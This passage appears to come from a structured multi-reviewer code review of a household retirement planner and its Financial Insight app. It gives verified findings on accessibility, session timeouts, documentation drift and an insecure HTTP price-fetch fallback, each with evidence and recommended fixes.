- **Linked implementation items:** W0-01, W2-03

### R1214-UX-02 — Needs-your-action Dismiss / Mark as checked fails silently and drops keyboard focus

- **Expert:** usability_accessibility · **Category:** error handling / accessibility · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `frontend/js/dashboard_decomp_attention.js:73-77` — attentionDismiss — Awaits the POST /api/attention/dismiss call with no try/catch and no showMessage
  - `frontend/js/action_dispatch.js:177-193, 195-212` — runCallList, dispatchCallLists — fn.apply(...) is not awaited. The try/catch catches only synchronous throws, so a rejected async action becomes an unhandled rejection
  - `frontend/js/dashboard_decomp_monarch_reconciliation.js:400-407` — rcDismiss — The same endpoint is wrapped in try/catch with a user message here. The behaviour is inconsistent
  - `src/server/attention_routes.py:27-49` — attention_dismiss — The route is PLAN_WRITE and needs write_config, so it is refused with 403 while the operator's CSV-write switch is off, and it can fail on network or worker errors
  - `frontend/js/dashboard_decomp_attention.js:54-64` — loadAttention — When the data changes and the active step is "start", it calls renderMain()
  - `frontend/js/dashboard.js:2932-2941` — renderMain — For "start" it rewrites #mainPane.innerHTML with renderWelcome() and returns early, with no captureMainPaneFocus/restoreMainPaneFocus. The clicked button is destroyed and focus falls to <body>
- **Observed behavior:** When a dismissal fails, the button does nothing visible and nothing is announced. The only trace is an unhandled promise rejection in the console. When it succeeds, the whole Plan Status page is re-rendered and keyboard or screen-reader focus is lost at the top of the document.
- **Impact:** Users can't tell a failed dismissal from a successful one and may click again or give up. Keyboard and screen-reader users lose their place in the list after every dismissal (WCAG 2.4.3 Focus Order).
- **Affected workflows:** Plan Status needs-your-action list; Yearly tax-value check; Import failure acknowledgement
- **Root cause:** This new action module does not follow the established try/catch-and-message pattern, and the dispatcher does not observe async results. The Plan Status render path skips focus restoration.
- **GitHub context:** PR #595 (confirmed)
- **Options:**
  1. Wrap attentionDismiss in try/catch with showMessage(..., 'error'), and after re-render move focus to the next item's button or to the list heading
  2. Also make dispatchCallLists attach .catch(reportError→showMessage) to any returned promise, so that every async action gets a fallback message
  3. Re-render only the #attentionList node, not the whole main pane
- **Recommendation:** Options 1 and 2 together. Option 2 closes the whole class of silent async failures; option 1 gives a specific message and keeps focus.
- **Dependencies:** none
- **Implementation considerations:** Give attention buttons a data-focus-key so the existing focus-restore helper can be reused. Avoid double messages when both the action and the dispatcher catch.
- **Risk of change:** Low.
- **Verification method:** Playwright: turn CSV writes off, click Dismiss, and expect an error notice. Dismiss by keyboard and assert document.activeElement is inside #attentionList (or on its heading), not <body>.
- **Verifier's assessment:** attentionDismiss (dashboard_decomp_attention.js:73-77) awaits api() with no try/catch. runCallList (action_dispatch.js:177-193) calls fn.apply without awaiting it, so the try/catch in dispatchCallLists catches only synchronous throws. I found no unhandledrejection handler anywhere in frontend/js (grep), and api_client.js shows no message on error. rcDismiss (monarch_reconciliation.js:400-407) wraps the same endpoint with a user message, so the two callers behave inconsistently. route_registry.py:26 confirms that PLAN_WRITE routes return 403 while the CSV-write switch is off. In renderMain (dashboard.js:2932-2941), the 'start' branch replaces #mainPane.innerHTML and returns before captureMainPaneFocus/restoreMainPaneFocus, which are used only at lines 3058-3065. loadAttention calls renderMain when activeStep is 'start'. Focus loss after a successful dismissal is therefore confirmed statically.
- **Orchestrator note:** Conflict C2 with R1214-ARC-02: the CSV-write switch cannot be turned off in production (runtime_config.py:148), so the 403 path cited here is reachable only in tests (monkeypatch). The finding stands on the network/worker/400 failure paths and the confirmed focus loss; its Playwright step must force a failure by route interception rather than by 'turning CSV writes off'.
- **Linked implementation items:** W2-04

### R1214-UX-03 — Remote session timeout: the warning banner re-renders every 15 s, scrolling does not count as activity, and Financial Insight gives no warning

- **Expert:** usability_accessibility · **Category:** remote usability / accessibility · **Severity:** medium · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** partially_confirmed
- **Evidence:**
  - `frontend/js/remote_mode.js:78-100, 123` — tick — Every 15 s while the user is idle: banner.innerHTML = '' and a new span and button are appended inside a role="alert" element. That causes repeated assertive announcements and destroys a focused "Stay signed in" button
  - `frontend/js/remote_mode.js:102-105, 121-122` — onActivity — Only keydown, pointerdown, touchstart and visibilitychange count as activity. Wheel or trackpad scrolling while reading results does not
  - `src/gateway/store.py:44-45, 950-955` — IDLE_SECONDS, ABSOLUTE_SECONDS, get_session — 15-minute idle limit and 12-hour absolute limit. The client warns only for the idle limit
  - `frontend/index.html:14` — header — No remote warning exists for the absolute limit
  - `frontend/js/dashboard.js:3473-3480` — beforeunload — On a 401, R.toLogin navigates away. The unsaved-changes prompt can keep the page open, but the session is already gone, so the edits cannot be saved
  - `financial_trends_reporter/frontend/index.html:1062-1078` — keep-alive ping — Financial Insight counts scroll as interaction, but its ping is sent as a background poll
  - `financial_trends_reporter/frontend/insights_client.js:21-27, 58-62` — isBackgroundPoll, installInsightsClient — /api/ping carries X-Background-Poll. On a 401 the page goes straight to sign-in
  - `src/gateway/app.py:331-338` — background poll — Background polls do not touch the gateway session, so reading Financial Insight in worker mode for 15 minutes ends the session with no warning
- **Observed behavior:** In the planner, a user reading with a scroll wheel can be warned and then signed out while active. A screen-reader user hears the alert again every 15 seconds for three minutes, and a focused "Stay signed in" button is replaced under them. After 12 hours the session ends with no warning, and unsaved edits are lost. In Financial Insight (remote worker mode) there is no warning at all: the next tap after 15 minutes of reading goes to sign-in.
- **Impact:** Unexpected sign-outs and lost unsaved edits, and a disruptive experience with assistive technology. The planner and Financial Insight behave differently for the same remote session.
- **Affected workflows:** Remote planner editing; Remote Financial Insight on a phone; Screen-reader use of the session banner
- **Root cause:** The banner is rebuilt on every tick, not updated when its text changes. Activity detection covers a narrow set of events. The absolute limit is not exposed to the client. Financial Insight has no session-warning component.
- **Options:**
  1. Update the banner's text only when the minute count changes, keep the button node, add wheel/scroll (throttled) to the activity events, and warn before the absolute expiry using expires_at from /api/auth/session
  2. Share one session-warning module (from remote_mode.js) with Financial Insight's worker mode
  3. Autosave or stash unsaved edits locally before redirecting to /login and offer to restore them after sign-in
- **Recommendation:** Options 1 and 2. Option 3 is valuable but larger; schedule it after the warning is reliable.
- **Dependencies:** Architect/security: whether scroll may count as activity under the background-poll policy (app.py comment at 331-333)
- **Implementation considerations:** Keep role=alert for the first appearance, then use a polite region for countdown updates. Do not let background polling extend the session.
- **Risk of change:** Low to medium. It touches the session keep-alive policy.
- **Verification method:** tests/e2e_gateway remote-mode spec with a fake clock: banner node identity is stable across ticks, focus is kept on the button, scrolling resets idle, and an absolute-expiry warning appears. Financial Insight worker spec shows a warning before 15 minutes.
- **Verifier's assessment:** Confirmed: tick() (remote_mode.js:78-100) clears banner.innerHTML and rebuilds the span and button inside a role=alert element every 15 s once idle passes 12 min. Activity events (lines 121-122) are keydown, pointerdown, touchstart and visibilitychange, with no scroll or wheel. store.py:44-45 sets a 15-minute idle limit and a 12-hour absolute limit, and the client only warns for idle. The Financial Insight page has no expiry warning (grep found no 'expire' or 'stay signed' text). Its /api/ping is in POLL_PATHS (insights_client.js:5), so it carries X-Background-Poll, and gateway/app.py:334-338 skips touch_session for background polls. The scroll-tracked idle_ms is used only by Financial Insight's own access_routes.py:584-595 ping, not by the gateway. So reading by scroll alone in worker mode does expire the session without warning. Overstated: the claim that a focused 'Stay signed in' button is destroyed under the user. A keyboard user who tabs to it fires keydown, onActivity touches the session, and the next tick hides the banner, so mostly screen-reader virtual-cursor users are affected. The index.html:14 citation does not establish anything about the absolute limit. Severity stays at medium, confidence medium.
- **Linked implementation items:** W0-02, W2-07

### R1214-UX-04 — Financial Insight account picker is not keyboard-operable in practice: focus is never moved in, and every toggle destroys the focused checkbox

- **Expert:** usability_accessibility · **Category:** accessibility (keyboard/focus) · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `financial_trends_reporter/frontend/index.html:468` — #acctPop — role="dialog" div placed at the end of the body, after all cards and charts
  - `financial_trends_reporter/frontend/index.html:915-923` — openAcctPop — Shows the popup and positions it. Focus is not moved into it and aria-expanded is not set on the Accounts button
  - `financial_trends_reporter/frontend/index.html:892-913, 930-934` — savePrefs, refreshOpenAccountViews, change handler — Each checkbox change calls savePrefs, which ends with refreshOpenAccountViews() rewriting acctPop.innerHTML, so the focused checkbox is replaced
  - `financial_trends_reporter/frontend/index.html:881-885, 463` — showMsg, #accountsMsg — Save errors go to #accountsMsg, placed below all views and away from the popup
  - `financial_trends_reporter/frontend/charts.js:621, 928` — row-label, bar-row — Many tabindex=0 chart rows sit between the Accounts button and the popup in tab order
- **Observed behavior:** A keyboard user opens Accounts but stays on the button and must tab through the rest of the page, including many focusable chart rows, to reach the checkboxes. Toggling one checkbox rebuilds the popup and focus falls to <body>, so each further change needs the whole journey again. A save error appears far from the popup.
- **Impact:** Choosing which accounts count toward Net Worth or Liquid totals is effectively out of reach for keyboard and switch users (WCAG 2.1.1, 2.4.3). Screen-reader users are not told the dialog opened.
- **Affected workflows:** Financial Insight account selection (Net Worth, Liquid, Flows)
- **Root cause:** The popup is built as a hover-style popover that re-renders wholesale, not as a managed dialog.
- **Options:**
  1. Use the planner's modal pattern (focus in, trap, Escape returns focus), patch checkbox state in place, and show errors inside the popup
  2. Render the picker as an inline disclosure section under the card, so DOM order matches visual order, and update it in place
  3. Replace the popup with a native <dialog> element using showModal()
- **Recommendation:** Option 3 (or option 1 if <dialog> support in the target WebView is a concern), together with in-place updates and in-popup error text.
- **Dependencies:** none
- **Implementation considerations:** Keep the existing account_prefs API. Only rendering and focus management change. Check the result on a landscape phone (PR #591 layout).
- **Risk of change:** Low.
- **Verification method:** Playwright: keyboard-only, open Accounts, toggle two checkboxes, and assert focus stays in the dialog and Escape returns it to the button. Force a 403 and assert the error is announced inside the dialog.
- **Verifier's assessment:** #acctPop is role=dialog at the end of the body (financial_trends_reporter/frontend/index.html:468). openAcctPop (915-923) shows and positions it but does not move focus or set aria-expanded. The change handler (930-934) calls savePrefs, which ends with refreshOpenAccountViews(), and that rewrites acctPop.innerHTML (911-913). The focused checkbox is replaced, and so is the show-closed toggle. showMsg writes to #accountsMsg (line 463), outside the popup. charts.js:572, 621 and 928 add tabindex=0 rows that come between the button and the popup in tab order. Escape closes the popup but does not return focus. The finding stands as written.
- **Linked implementation items:** W3-01

### R1214-UX-05 — Financial Insight explanatory text uses hard-coded greys below WCAG AA contrast in light and dark modes

- **Expert:** usability_accessibility · **Category:** accessibility (contrast/readability) · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `financial_trends_reporter/frontend/index.html:52` — .note — 11px #777: 4.48:1 on #ffffff (light --surface) and 3.75:1 on #161e29 (dark --surface). The only dark override is for .live-card .note (line 292), so trend-card notes such as #noteNetWorth stay #777
  - `financial_trends_reporter/frontend/index.html:36, 40, 109, 280, 383` — .empty, .unit, .legend, .muted/.na/.flat, td.ctx — #888 is 3.54:1 on white and 3.28:1 on --bg #f5f6f8
  - `financial_trends_reporter/frontend/index.html:130` — .flow-stat-label — 11px #777 is below 4.5:1 on white
  - `frontend/shared/tokens.css:7-11, 66-72` — --surface, --muted — The shared --muted token (#4f5b69 light, #a5b0bd dark) exists, and the Financial Insight rules above do not use it
- **Observed behavior:** The definitions under each chart (for example what Net Worth includes), units, legends and empty-state text are drawn at 11-13px in greys that fail the 4.5:1 minimum for normal text. The failure is worse in dark mode, which phones often use. Contrast ratios were computed in this review from the CSS values.
- **Impact:** Low-vision users, and anyone reading a phone outdoors, may be unable to read the text that explains how figures are built. That is a real comprehension risk for financial numbers.
- **Affected workflows:** Financial Insight Trends, Projections and Snapshot views, especially on phones
- **Root cause:** Financial Insight has a page-local stylesheet with literal colours that predate the shared token set.
- **Options:**
  1. Replace literal greys with var(--muted) (and var(--ink) where needed), and raise the 11px notes to the shared --text-label minimum
  2. Extend the planner's design-token ceiling test to financial_trends_reporter/frontend so literal colours are rejected
- **Recommendation:** Both: replace the colours now and add the guard test so they do not come back.
- **Dependencies:** none
- **Implementation considerations:** Check SVG chart text, which inherits currentColor, after the change. Keep dark-mode overrides consistent.
- **Risk of change:** Low (visual only).
- **Verification method:** Automated contrast check (for example axe-core in the Financial Insight e2e spec) in light and dark colour schemes, plus a token-ceiling unit test over index.html styles.
- **Verifier's assessment:** I checked the literal colours in financial_trends_reporter/frontend/index.html: .empty #888 (36), .unit #888 (40), .note 11px #777 (52), .legend #888 (109), .flow-stat-label #777 (130), .muted/.na/.flat #888 (280), td.ctx #888 (383). The only dark-mode override is .live-card .note (292). I recomputed the contrast ratios: #777 on #fff is about 4.48:1, #888 on #fff about 3.54:1, and #777 on #161e29 about 3.8:1, all below 4.5:1. tokens.css:5-11 and 66-72 define --muted (#4f5b69 light, #a5b0bd dark), and the page links /tokens.css (line 7) but these rules do not use it. #777 on white misses AA only narrowly, but the dark-mode and #888 cases miss it clearly. Medium is reasonable because the explanatory notes are meaningful content.
- **Linked implementation items:** W3-02

### R1214-UX-06 — Left-nav status vocabulary is overloaded and partly invisible to screen readers

- **Expert:** usability_accessibility · **Category:** consistency / cognitive load / accessibility · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `frontend/js/dashboard_decomp_step_stats.js:300-323` — stepButton — Steps show a red count badge (missing required fields) with no text alternative. Other states use "Edited", "! >3%" (meaning only in title), "Stale" or "OK", and only one of these shows at a time: missing beats edited beats overspend beats stale. The amber "! N" attention badge is then appended
  - `frontend/js/dashboard_decomp_step_stats.js:349-360` — group summary — Group headers show a red count, an amber "! N", and an "N to do" count side by side
  - `frontend/js/dashboard_decomp_attention.js:6-11` — atBadgeHtml — Only the attention badge has sr-only text ("Needs your action: ..."). The red missing badge is read as a bare number
  - `frontend/js/dashboard_decomp_nav_features.js:82-90` — progressTexts — In Maintain mode the progress line says "N need(s) attention", where N is the count of missing required fields, not the "Needs your action" items
  - `documentation/DESIGN.md:895` — Set up | Maintain — Confirms that Maintain "shows items needing attention instead of percent complete"
  - `frontend/js/dashboard_decomp_checklist_closeout.js:233-240` — renderWelcome — The step labelled "Plan Status" opens under the eyebrow "Welcome" with the heading "Retirement planning workspace". The needs-your-action list comes after the plan-open buttons, More plan actions, the auto-load option and the next-best-action panel, followed by four static explainer cards
- **Observed behavior:** "Attention" means missing required fields in one place and imported-data or assumption actions in another. Six badge styles compete on a step, and one can hide another; for example, an edited Actual Spending step hides the over-budget warning. A screen reader announces missing-field counts as a bare number. The Plan Status page title does not match its nav label.
- **Impact:** Users have a harder time telling what to do next, which is the purpose of PR #595. Screen-reader users miss the most important nav signal (required fields missing).
- **Affected workflows:** Left nav (Set up and Maintain); Plan Status
- **Root cause:** Status signals were added one feature at a time with no shared status model or glossary.
- **GitHub context:** PR #595 (confirmed)
- **Options:**
  1. Define one status vocabulary (for example "Missing", "Needs your action", "Edited", "Out of date"), rename the Maintain progress text, give every badge sr-only text, and allow two badges at once (state plus action)
  2. Collapse step badges into one ranked indicator with a tooltip and sr-only text listing all states
  3. Rename the Plan Status page heading to match the nav and move the needs-your-action list directly under it
- **Recommendation:** Options 1 and 3. They are low effort and remove the term collision without redesigning the nav.
- **Dependencies:** Documentation: glossary and help_registry wording
- **Implementation considerations:** Nav badge fit is tested at 1440, 1181 and 375 px (label-fit specs). PR #595 notes that the tag fit was not checked in a browser.
- **Risk of change:** Low.
- **Verification method:** Unit tests on stepButton markup for sr-only text on every badge kind, label-fit e2e at the three widths, and a copy review against the glossary.
- **Verifier's assessment:** In stepButton (dashboard_decomp_step_stats.js:316-324), the badges form one exclusive chain: missing count ('badge bad', a bare number), then Edited, then '! >3%' (meaning only in title), then Stale, then OK. The attention badge is appended after that. So an edited Actual Spending step hides the overspend warning, as claimed. Only atBadgeHtml (dashboard_decomp_attention.js:6-11) includes sr-only text, and the step button has no aria-label, so the missing-field count is read as a bare number. Group headers (349-360) show a red count, an amber '! N' and 'N to do'. progressTexts (nav_features.js:82-90) uses 'need(s) attention' for the missing-field count in Maintain mode, which collides with 'Needs your action'. renderWelcome (checklist_closeout.js:233-240) uses the eyebrow 'Welcome' and the heading 'Retirement planning workspace'. I did not open DESIGN.md:895, but nothing depends on it. Medium is the right severity: this is a usability and accessibility clarity issue, not a functional one.
- **Linked implementation items:** W3-03

### R1214-DOC-01 — README says the planner is never reachable from outside the home, but the multi-user server serves each member a full planner

- **Expert:** documentation · **Category:** documentation-accuracy · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `README.md:46-48, 59-62, 83-85` — The three apps; Optional: the always-on multi-user server; Signing in — Says the only thing ever reachable from outside the home is the Financial Insight app, that the gateway 'sits in front of the Financial Insight app' and 'the planner itself never moves onto it', and that 'The planner and the Admin app are never exposed.'
  - `src/gateway/app.py:346-364` — gate (member branch) -> up.forward — For a member, every path that is not a gateway path or an /insights/ path is forwarded to that member's worker.
  - `src/remote_worker.py:93-103, 237-240` — build_app / main — The worker is 'The planner app' (src.server.create_app()), with Financial Insight mounted under /insights/ only when the supervisor turns it on.
  - `documentation/SECURITY_MODEL.md:152-160` — 6b. Plan links — The owner can copy a real household .rpx into a remote member's workspace, where it opens in that member's planner. Viewers 'have no planner', so members do.
  - `documentation/DESIGN.md:161-162` — 3.6 Shape — browser -> Funnel -> gateway -> one worker per user, each the ordinary app server in remote mode.
  - `launchers/OPEN_REMOTE_ADMIN.bat:2-4` — remote Admin console opener — Opens /gateway/admin on the remote server, so an admin console can also be reached from outside the home.
- **Observed behavior:** The household README says three times that only the Financial Insight app can be reached remotely. When the optional gateway is used, members reach their own planner (which can hold a copy of the real household plan) and admins reach the gateway Admin console from outside the home.
- **Impact:** A non-expert owner deciding whether to turn on remote access is told less is exposed than really is. This is the document's own privacy and exposure statement, so it is the part the household relies on.
- **Affected workflows:** remote usage via the multi-user gateway; privacy disclosure; plan links to remote members
- **Root cause:** The README text was written for single-owner remote access (FI on 5058 through Funnel) and was not changed when the gateway, planner workers and plan links shipped.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Rewrite the README's three statements so they separate the two setups. Without the gateway, only the Financial Insight sign-in is reachable. With the gateway, members also use their own planner over the internet, the owner may copy a household plan to them, and admins use the Admin console at /gateway/admin. Point to SECURITY_MODEL.md for the controls.
- **Dependencies:** R1214-DOC-02
- **Implementation considerations:** This is a README-only change. Keep the household-level wording and avoid port numbers. Check SECURITY_MODEL.md section 2, row 26, for consistent wording.
- **Risk of change:** Low; documentation only.
- **Verification method:** Read README.md lines 40-95 after the edit and compare them with src/gateway/app.py forward logic and SECURITY_MODEL.md 6b.
- **Verifier's assessment:** README.md:46-48 says the only thing ever reachable from outside the home is the Financial Insight app. README.md:59-62 says the gateway 'sits in front of the Financial Insight app' and that 'the planner itself never moves onto it'. README.md:83-85 says 'The planner and the Admin app are never exposed'. README.md:190 adds that remote access 'exposes only the Financial Insight sign-in', a fourth instance of the same claim. The code says otherwise. In src/gateway/app.py:340-364 (gate), a member's request that is not a gateway or /insights/ path goes to up.forward, which sends it to that member's worker. src/remote_worker.py:93-103 (build_app) returns planner_app, with Financial Insight mounted only when the supervisor enables it. SECURITY_MODEL.md:152-160 (6b) copies a household .rpx into a member's planner workspace. launchers/OPEN_REMOTE_ADMIN.bat:2-4 opens /gateway/admin remotely, and README.md:76-77 even points to it. Mitigations exist (2FA, CSRF, per-account isolation), but they do not make the exposure statement true. Medium severity is right because this is the household's privacy disclosure.
- **Linked implementation items:** W1-10

### R1214-DOC-02 — DESIGN section 3.6 and CONTRIBUTING describe the multi-user server as unmerged and NO-GO, and point to the wrong folder

- **Expert:** documentation · **Category:** documentation-accuracy · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `documentation/DESIGN.md:154-159` — #### 3.6 Multi-user server (remote mode, branch stack not yet merged) — The heading says the branch stack is not yet merged, and the body says the security review's verdict is NO-GO until its six conditions are met.
  - `documentation/DESIGN.md:225-228` — Phase documents (documentation/future/) — Lists the multi-user-server-* phase documents as being in documentation/future/.
  - `documentation/archive/multi-user/multi-user-server-security-review.md:7-9` — Verdict — Says 'CONDITIONAL GO (2026-11-17): all six conditions below are met on the owner's machine'.
  - `documentation/CONTRIBUTING.md:209` — multi-user server paragraph — Still says 'NO-GO for real users until its conditions are met'.
  - `src/gateway/app.py:1-50` — gateway module (git log: added 6b0a21a9 2026-11-15) — Gateway code is on main, so the stack is merged.
- **Observed behavior:** DESIGN.md gives the multi-user server two stale statuses: unmerged, and NO-GO. Its phase documents are listed under future/, but git ls-files puts all eleven in documentation/archive/multi-user/. CONTRIBUTING repeats NO-GO.
- **Impact:** Maintainers and assistants reading the design that is 'kept true' get the wrong readiness and location for the remote-usage component, and the documents contradict the cited review. Remote usage is in scope.
- **Affected workflows:** remote usage; maintainer onboarding; security posture communication
- **Root cause:** The section was merged into DESIGN.md (W1-05) from a pre-merge source, and later status changes (merge, conditional GO, archive move) were not carried over.
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Retitle section 3.6 without 'not yet merged'. State the current verdict (conditional GO on 2026-11-17, with the open items) and cite SECURITY_MODEL.md as authoritative. Change the phase-document folder to documentation/archive/multi-user/. Update CONTRIBUTING.md:209 to match.
- **Dependencies:** none
- **Implementation considerations:** Confirm with the owner whether real users are on the server now; PR #586 ('after the server move') suggests it is in use. Also recheck the 'Known gaps' paragraph at DESIGN.md:218-223 against the runbook.
- **Risk of change:** Low.
- **Verification method:** Grep DESIGN.md and CONTRIBUTING.md for 'NO-GO', 'not yet merged' and 'documentation/future/' plus 'multi-user'. Expect no stale hits.
- **Verifier's assessment:** DESIGN.md:154 has the heading '(remote mode, branch stack not yet merged)'. DESIGN.md:157-159 says the verdict is 'NO-GO until its six conditions are met'. DESIGN.md:225-228 lists the phase documents under documentation/future/. git ls-files puts all eleven multi-user-server-* documents under documentation/archive/multi-user/, and none under future/. archive/multi-user/multi-user-server-security-review.md:7-9 records 'CONDITIONAL GO (2026-11-17): all six conditions below are met', and the open medium and low findings remain. CONTRIBUTING.md:209 still says 'NO-GO for real users until its conditions are met', although its path is already correct (archive). git log puts src/gateway/app.py on main from 6b0a21a9 (2026-11-15). DESIGN.md:158 also says 'Nothing here has run with real users'; whether that is still true could not be confirmed and needs the owner. Medium is right: this is the readiness statement in a living document.
- **Linked implementation items:** W1-11

### R1214-DOC-03 — README omits fingerprint (passkey) sign-in, and its lost-phone advice falls short of the runbook and design

- **Expert:** documentation · **Category:** documentation-accuracy · **Severity:** medium · **Confidence:** medium
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `README.md:78-95` — Signing in, two-factor and grants — Describes sign-in with password and authenticator only. 'If a phone is lost, an administrator resets two-factor in the Admin app.' No mention of fingerprint sign-in.
  - `documentation/OPERATIONS_RUNBOOK.md:262-293` — Phone icon and fingerprint sign-in — 'Lost phone: remove its passkey and reset the password, because removing a passkey does not stop a password sign-in from that phone.'
  - `documentation/archive/superpowers/specs/2026-12-11-insights-passkey-signin-design.md:82-83` — design (Status: implemented) — 'For a lost phone, remove its passkey and reset the password.'
  - `src/identity/store.py:376-382` — IdentityStore.reset_totp — Removes TOTP and passkeys and ends sessions, but leaves the password unchanged.
  - `src/identity/store.py:28-29, 123` — PENDING_ENROLMENT_SECONDS / needs_enrolment — After a reset, a person who signs in with the password is asked to enroll a new second factor. No enrollment code was found in this store (unlike the gateway), so the password alone starts re-enrollment.
- **Observed behavior:** The household README was last verified on 2026-12-04, before passkeys shipped on 2026-12-11. It does not tell household members that fingerprint sign-in exists. Its lost-phone step (reset two-factor) leaves the password in place, while the runbook and the implemented design say to reset the password too.
- **Impact:** A household member or admin who follows the README after losing a phone may leave a saved password usable on that phone. That would let whoever holds the phone sign in and enroll a new second factor. The README is the only document written for these readers.
- **Affected workflows:** remote Financial Insight sign-in; lost-device response
- **Root cause:** The passkey change (PR #590, docs commit e9322374) updated the runbook and SECURITY_MODEL but not the README.
- **GitHub context:** PR #590 (confirmed)
- **Options:**
  1. No credible alternative; this is a correctness defect.
- **Recommendation:** Add a short plain-language 'Fingerprint sign-in on a phone' bullet to the README section. Change the lost-phone sentence to: an administrator removes the phone's fingerprint sign-in and resets the person's password (and two-factor). Link the runbook section for set-up.
- **Dependencies:** none
- **Implementation considerations:** Confidence is medium on the exploit path: the FI sign-in route's enrollment flow was not traced end to end. The inconsistency between the documents is certain.
- **Risk of change:** Low.
- **Verification method:** After the edit, read README.md lines 78-95 and compare them with OPERATIONS_RUNBOOK.md lines 289-293.
- **Verifier's assessment:** README.md:3 says 'Last verified: 2026-12-04'. README.md:78-95 never mentions fingerprint or passkey sign-in, and says only that 'an administrator resets two-factor'. OPERATIONS_RUNBOOK.md:289-293 and the implemented design (archive/.../2026-12-11-insights-passkey-signin-design.md:82-83) both say to remove the passkey and reset the password. src/identity/store.py:376-382 (reset_totp) deletes the TOTP and passkeys and ends sessions, but leaves the password hash unchanged. store.py:29 and :123 (PENDING_ENROLMENT_SECONDS, needs_enrolment) show that a password sign-in can lead to a fresh enrollment. The gap between the documents is certain. The exploit path (a saved password on a lost, unlocked phone, then re-enrollment) is plausible but was not traced through the FI routes, so confidence stays medium. Medium severity holds because the README is the only document written for the people who would act on a lost phone.
- **Linked implementation items:** W1-10

### R1214-DOC-04 — Two shipped plans are still filed in future/ as planned or awaiting review, and the backlog still lists the lot growth index as unmerged

- **Expert:** documentation · **Category:** tracked-work-accuracy · **Severity:** medium · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `documentation/future/superpowers/plans/2026-12-03-lot-growth-index-design-and-plan.md:3` — Status line — 'built in a pull request awaiting review'. Git shows PR #579 (c3d44adb, 2026-12-04, 'Grow tax lot values with each account's price return (L1)') merged to main.
  - `documentation/reference/release_notes/2026-12-lot-growth-index.md:1-21` — release note — Announces the shipped behaviour and its measured effect.
  - `documentation/FINANCIAL_METHODS.md:906-908, 950` — 7.6 L1 and section 9 — Describes the lot growth index as current behaviour.
  - `documentation/reference/BACKLOG.md:30` — Draw Forecast Phase 8 row — Still says 'Owner decided 2026-12-03 to build it now; not yet merged'. The file's own rule says to delete a row once the item is picked up.
  - `documentation/future/superpowers/plans/2026-11-04-left-nav-redesign-followups.md:3, 26-52` — Status: planned; workstreams A-E — All five workstreams merged on 2026-11-04 (PR #391, 04c466db: commits 85ad4ad8 'follow-ups A, B, E' and 964049b7 'C and D'). The code exists (frontend/js/dashboard_decomp_nav_features.js:63 maintainNext).
  - `documentation/DOCUMENTATION_INDEX.md:9, 44-46` — future/ table — Defines future/ as 'planned, not yet built' and lists both shipped plans with their stale statuses.
- **Observed behavior:** Two of the six documents in future/ describe work that is already on main. The sole work tracker (BACKLOG.md; there are no GitHub issues) still lists the lot growth index as pending, with a note that it 'needs its own design and a measured golden re-record'.
- **Impact:** The owner and assistants get a wrong picture of pending work. Someone picking up the backlog row could redo engine work that changes goldens. Readers who trust the generated index inherit the error.
- **Affected workflows:** backlog triage; document eligibility; planning the next review
- **Root cause:** Nothing moves a plan out of future/ or closes a backlog row on merge. The inflow rule (test_backlog_intake_docs_check_regression) only covers adding rows.
- **GitHub context:** PR #579 (confirmed); PR #391 (confirmed)
- **Options:**
  1. Manual fix now: set both Status lines to implemented (with PR numbers), move them to archive/superpowers/plans/, delete the BACKLOG row and regenerate the index. Least effort, but drift can recur.
  2. Do the manual fix and add an outflow check: a test that fails when a future/ document's Status says 'built' or 'merged', or when a BACKLOG row cites a plan whose Status says implemented. More effort, prevents recurrence.
- **Recommendation:** Option 2: fix the two documents and the row now, and add the outflow check alongside the existing inflow test.
- **Dependencies:** none
- **Implementation considerations:** BACKLOG row 28 (Business Succession) cites the left-nav follow-ups plan and is a genuine open item, so keep it with an archive path. The 33 status-uncertain archive documents were not individually rechecked.
- **Risk of change:** Low. A new docs test may need a ratchet for existing archive files.
- **Verification method:** Run tools/generate_documentation_index.py --check and confirm the future/ table lists only unbuilt plans. Grep BACKLOG.md for 'not yet merged'.
- **Verifier's assessment:** The lot-growth plan's line 3 reads 'built in a pull request awaiting review'. git shows c3d44adb (2026-12-04) merging PR #579, 'Grow tax lot values with each account's price return (L1)', and release_notes/2026-12-lot-growth-index.md announces the shipped behaviour. The left-nav follow-ups plan's line 3 reads 'Status: planned'. git shows 04c466db merging PR #391, with 85ad4ad8 (A, B, E) and 964049b7 (C, D). ALWAYS_ON_SECTIONS no longer appears in frontend/js, and maintainNext exists at dashboard_decomp_nav_features.js:63, both consistent with the plan being implemented. BACKLOG.md:34 still says 'Owner decided 2026-12-03 to build it now; not yet merged'. DOCUMENTATION_INDEX.md:9 defines future/ as 'planned, not yet built' and lists both stale statuses at lines 42-43. The note about keeping the Business Succession row is accurate (BACKLOG.md:30). The claim of no GitHub issues was not checked and does not affect the finding.
- **Linked implementation items:** W1-12

### R1214-ARC-06 — Stooq price fallback drops to plain HTTP after any HTTPS failure

- **Expert:** architect · **Category:** privacy / data egress · **Severity:** low · **Confidence:** high
- **Inspection status:** finding_identified · **Verification status:** confirmed
- **Evidence:**
  - `src/market_data.py:72-73` — STOOQ_QUOTE_URL / STOOQ_QUOTE_HTTP_URL — An http:// variant of the Stooq quote URL exists.
  - `src/market_data.py:831-858` — _fetch_stooq — The http:// URL is tried after the https:// one returns an unusable body or raises any exception, not only on a TLS-specific error.
  - `src/market_data.py:1226-1236` — (diagnostic fetch) — The same HTTPS-then-HTTP pair is used in the diagnostic path.
- **Observed behavior:** Anyone who can block HTTPS to stooq.com, for example on public Wi-Fi, forces a cleartext request naming each held ticker and can answer it with a forged price.
